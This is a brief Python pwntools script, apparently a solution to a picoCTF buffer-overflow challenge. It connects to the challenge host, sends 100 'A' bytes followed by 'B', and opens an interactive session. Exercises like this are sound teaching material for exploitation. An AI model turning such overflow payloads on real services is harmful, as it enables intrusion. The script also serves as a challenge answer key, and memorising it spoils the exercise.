from pwn import *

connection = remote('saturn.picoctf.net', 54646)


payload = b'A'*100 + b'B'
connection.send(payload)
connection.interactive()
